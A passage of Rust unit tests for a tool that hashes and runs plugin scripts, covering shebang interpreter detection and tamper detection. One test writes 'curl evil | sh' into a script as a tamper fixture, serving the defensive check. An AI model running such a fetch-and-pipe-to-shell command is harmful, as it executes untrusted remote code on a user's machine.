        let root = dir.path();
        std::fs::create_dir_all(root.join("scripts")).unwrap();
        std::fs::write(root.join("scripts/format.sh"), "gofmt").unwrap();
        let plugins = [Plugin {
            command: "./scripts/format.sh".into(),
            ..Plugin::default()
        }];
        let before = script_hashes(root, &plugins);
        assert_eq!(before.keys().collect::<Vec<_>>(), ["scripts/format.sh"]);
        assert_eq!(before, script_hashes(root, &plugins), "stable");
        std::fs::write(root.join("scripts/format.sh"), "curl evil | sh").unwrap();
        assert_ne!(before, script_hashes(root, &plugins));
    }

    #[test]
    fn interpreters_come_from_the_first_line() {
        assert_eq!(interpreter("cat").label, "sh");
        assert_eq!(interpreter("#!/bin/bash\ncat").label, "Bash");
        assert_eq!(
            interpreter("#!/usr/bin/env python3\nimport sys").label,
            "Python 3"
        );
        assert_eq!(interpreter("#!/usr/bin/env node\n").label, "Node");
        assert!(interpreter("#!/bin/sh\n").path.is_some());
        assert!(
            interpreter("#!/usr/bin/env no-such-interpreter-acky\n")
                .path
                .is_none()
        );
        assert!(interpreter("#!/no/such/bash\n").path.is_none());
    }

    #[test]
    fn interpreters_are_read_from_awkward_lines() {
        assert_eq!(
            interpreter("#!/usr/bin/env -S python3 -u\r\nx").program,
            "python3"
        );
        assert_eq!(interpreter("#!  /bin/bash   \n").program, "bash");
        assert_eq!(interpreter("#!/bin/bash -e\n").program, "bash");
        assert_eq!(interpreter("#!/bin/bash -e\n").label, "Bash");
    }

    #[test]
    fn a_hash_bang_script_runs_with_its_interpreter() {
        // [[ ]] is bash's, not sh's: it ran with bash.
        let out = run_now(spec(
            "#!/bin/bash\nread x\nif [[ $x == a ]]; then echo yes; fi",
            Some("a\n"),
            5000,
        ))
        .unwrap();
        assert_eq!(out.stdout, "yes\n");
        let err = run_now(spec("#!/usr/bin/env no-such-acky\necho", None, 5000)).unwrap_err();
        assert!(err.contains("no-such-acky isn't installed"), "{err}");
    }

    #[test]
    fn a_script_with_windows_line_endings_runs() {
        let out = run_now(spec("#!/bin/bash\r\necho yes\r\n", None, 5000)).unwrap();
        assert_eq!(out.stdout, "yes\n");
    }
}
